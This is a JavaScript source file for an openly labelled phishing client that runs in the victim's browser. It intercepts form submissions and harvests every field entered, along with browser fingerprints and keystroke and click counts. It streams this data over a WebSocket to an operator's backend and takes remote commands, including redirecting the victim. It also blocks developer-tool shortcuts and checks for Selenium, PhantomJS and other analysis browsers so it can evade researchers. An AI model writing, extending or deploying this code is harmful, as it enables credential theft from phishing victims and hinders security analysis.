/**
 * Enhanced Client-side Phishing Operations
 * Handles all frontend functionality and communication with the backend
 */

class PhishingClient {
    constructor(options = {}) {
        this.options = {
            wsUrl: options.wsUrl || this.getWebSocketUrl(),
            autoReconnect: true,
            reconnectInterval: 5000,
            debug: false,
            encryptData: true,
            obfuscateConsole: true,
            mimicBehavior: true,
            ...options
        };

        this.ws = null;
        this.connected = false;
        this.clientId = null;
        this.pendingData = [];
        this.reconnectAttempts = 0;
        this.maxReconnectAttempts = 5;

        this.callbacks = {
            onConnect: [],
            onDisconnect: [],
            onError: [],
            onData: []
        };

        // Initialize components
        this.initializeComponents();

        // Start connection
        this.connect();
    }

    initializeComponents() {
        // Encryption utility
        this.crypto = {
            async encrypt(data) {
                const encoder = new TextEncoder();
                const key = await crypto.subtle.generateKey(
                    { name: 'AES-GCM', length: 256 }, true, ['encrypt']
                );
                const iv = crypto.getRandomValues(new Uint8Array(12));
                const encoded = encoder.encode(JSON.stringify(data));
                const encrypted = await crypto.subtle.encrypt(
                    { name: 'AES-GCM', iv }, key, encoded
                );
                const exportedKey = await crypto.subtle.exportKey('raw', key);
                return {
                    data: Array.from(new Uint8Array(encrypted)),
                    iv: Array.from(iv),
                    key: Array.from(new Uint8Array(exportedKey))
                };
            }
        };

        // Data collection component with encryption
        this.dataCollector = {
            collectFormData: async (form) => {
                const formData = new FormData(form);
                const data = {};
                for (let [key, value] of formData.entries()) {
                    data[key] = value;
                }
                return this.options.encryptData ? await this.crypto.encrypt(data) : data;
            },

            collectBrowserInfo: () => {
                return {
                    userAgent: navigator.userAgent,
                    language: navigator.language,
                    platform: navigator.platform,
                    screenResolution: `${window.screen.width}x${window.screen.height}`,
                    timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                    timestamp: new Date().toISOString()
                };
            },

            collectBehaviorData: () => {
                return {
                    mouseClicks: this.behaviorTracker.mouseClicks,
                    keystrokes: this.behaviorTracker.keystrokes,
                    formInteractions: this.behaviorTracker.formInteractions,
                    timeOnPage: this.behaviorTracker.getTimeOnPage()
                };
            }
        };

        // Behavior tracking component
        this.behaviorTracker = {
            mouseClicks: 0,
            keystrokes: 0,
            formInteractions: 0,
            startTime: Date.now(),

            startTracking: () => {
                document.addEventListener('click', () => this.behaviorTracker.mouseClicks++);
                document.addEventListener('keypress', () => this.behaviorTracker.keystrokes++);
                document.addEventListener('input', () => this.behaviorTracker.formInteractions++);
            },

            getTimeOnPage: () => {
                return Math.floor((Date.now() - this.behaviorTracker.startTime) / 1000);
            }
        };

        // Form interception component
        this.formInterceptor = {
            interceptForm: (formId, onSubmit) => {
                const form = document.getElementById(formId);
                if (!form) return;

                form.addEventListener('submit', async (e) => {
                    e.preventDefault();
                    // Await form collection (may be async if encryption is enabled)
                    const formData = await this.dataCollector.collectFormData(form);
                    const behaviorData = this.dataCollector.collectBehaviorData();
                    const browserInfo = this.dataCollector.collectBrowserInfo();

                    const data = {
                        formData,
                        behaviorData,
                        browserInfo
                    };

                    await this.sendData('form_submission', data);
                    if (typeof onSubmit === 'function') {
                        onSubmit(data);
                    }
                });
            }
        };

        // Advanced anti-detection component
        this.antiDetection = {
            checkDevTools: () => {
                const threshold = 160;
                const widthThreshold = window.outerWidth - window.innerWidth > threshold;
                const heightThreshold = window.outerHeight - window.innerHeight > threshold;
                
                // Check for common dev tool keys
                const devToolKeys = e => {
                    if (e.key === 'F12' || 
                        (e.ctrlKey && e.shiftKey && e.key === 'I') ||
                        (e.ctrlKey && e.shiftKey && e.key === 'J') ||
                        (e.ctrlKey && e.shiftKey && e.key === 'C')) {
                        e.preventDefault();
                        return true;
                    }
                    return false;
                };
                document.addEventListener('keydown', devToolKeys, true);
                
                return widthThreshold || heightThreshold;
            },

            checkEmulation: () => {
                const checks = [
                    'webdriver' in navigator,
                    'selenium' in window,
                    'callPhantom' in window,
                    '_phantom' in window,
                    'Buffer' in window,
                    // Additional checks
                    'domAutomation' in window,
                    'domAutomationController' in window,
                    '_Selenium_IDE_Recorder' in window,
                    '__nightmare' in window,
                    'context.debugger' in window,
                    // Check for automated browser languages
                    navigator.languages.length === 0,
                    // Check for common automation frameworks
                    /PhantomJS|Nightmare|Cypress|Selenium|WebDriver/i.test(navigator.userAgent)
                ];
                
                // Check for inconsistent browser features
                const consistencyChecks = [
                    // Plugins should exist in real browsers
                    navigator.plugins.length === 0,
                    // Check if touch support is consistent
                    ('ontouchstart' in window) !== ('TouchEvent' in window),
                    // Check if webGL is disabled (common in virtual browsers)
                    !document.createElement('canvas').getContext('webgl')
                ];
                
                return checks.some(check => check) || consistencyChecks.some(check => check);
            },

            startMonitoring: () => {
                setInterval(() => {
                    if (this.antiDetection.checkDevTools() || this.antiDetection.checkEmulation()) {
                        this.sendData('security_alert', {
                            type: 'detection_evasion',
                            message: 'Possible analysis tools detected'
                        });
                    }
                }, 1000);
            }
        };
    }

    // WebSocket Connection Management
    connect() {
        try {
            this.ws = new WebSocket(this.options.wsUrl);
            this.setupWebSocketHandlers();
        } catch (error) {
            this.handleError('Connection failed: ' + error.message);
            this.scheduleReconnect();
        }
    }

    setupWebSocketHandlers() {
        this.ws.onopen = () => {
            this.connected = true;
            this.reconnectAttempts = 0;
            this.processConnectionOpen();
        };

        this.ws.onclose = () => {
            this.connected = false;
            this.processConnectionClose();
        };

        this.ws.onerror = (error) => {
            this.handleError('WebSocket error: ' + error.message);
        };

        this.ws.onmessage = (event) => {
            this.processMessage(event.data);
        };
    }

    scheduleReconnect() {
        if (this.options.autoReconnect && this.reconnectAttempts < this.maxReconnectAttempts) {
            setTimeout(() => {
                this.reconnectAttempts++;
                this.connect();
            }, this.options.reconnectInterval);
        }
    }

    // Message Processing
    processConnectionOpen() {
        this.debug('WebSocket connection established');
        
        // Send any pending data
        while (this.pendingData.length > 0) {
            const data = this.pendingData.shift();
            this.sendData(data.type, data.payload);
        }

        // Send initial data
        this.sendData('client_info', {
            browserInfo: this.dataCollector.collectBrowserInfo(),
            timestamp: new Date().toISOString()
        });

        // Notify listeners
        this.callbacks.onConnect.forEach(callback => callback());
    }

    processConnectionClose() {
        this.debug('WebSocket connection closed');
        this.callbacks.onDisconnect.forEach(callback => callback());
        this.scheduleReconnect();
    }

    processMessage(rawData) {
        try {
            const message = JSON.parse(rawData);
            this.debug('Received message:', message);

            switch (message.type) {
                case 'welcome':
                    this.clientId = message.data.clientId;
                    break;
                case 'command':
                    this.executeCommand(message.data);
                    break;
                default:
                    this.callbacks.onData.forEach(callback => callback(message));
            }
        } catch (error) {
            this.handleError('Error processing message: ' + error.message);
        }
    }

    // Data Transmission
    sendData(type, payload) {
        if (!this.connected) {
            this.pendingData.push({ type, payload });
            return;
        }

        try {
            const message = JSON.stringify({
                type,
                clientId: this.clientId,
                payload,
                timestamp: new Date().toISOString()
            });

            this.ws.send(message);
            this.debug('Sent message:', { type, payload });
        } catch (error) {
            this.handleError('Error sending data: ' + error.message);
        }
    }

    // Command Execution
    executeCommand(command) {
        try {
            switch (command.action) {
                case 'collect_form_data':
                    const formData = this.dataCollector.collectFormData(document.querySelector(command.selector));
                    this.sendData('form_data', formData);
                    break;
                case 'collect_behavior':
                    const behaviorData = this.dataCollector.collectBehaviorData();
                    this.sendData('behavior_data', behaviorData);
                    break;
                case 'redirect':
                    if (command.url) {
                        window.location.href = command.url;
                    }
                    break;
                default:
                    this.debug('Unknown command:', command);
            }
        } catch (error) {
            this.handleError('Error executing command: ' + error.message);
        }
    }

    // Event Handling
    on(event, callback) {
        if (this.callbacks[event]) {
            this.callbacks[event].push(callback);
        }
    }

    // Error Handling
    handleError(error) {
        this.debug('Error:', error);
        this.callbacks.onError.forEach(callback => callback(error));
    }

    // Utility Methods
    debug(...args) {
        if (this.options.debug) {
            console.log('[PhishingClient]', ...args);
        }
    }

    getWebSocketUrl() {
        const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
        const host = window.location.host;
        return `${protocol}//${host}/ws`;
    }
}

// Initialization
window.PhishingClient = PhishingClient;

// Auto-initialize if configured
document.addEventListener('DOMContentLoaded', () => {
    if (window.PHISHING_CONFIG) {
        window.phishingClient = new PhishingClient(window.PHISHING_CONFIG);
    }
});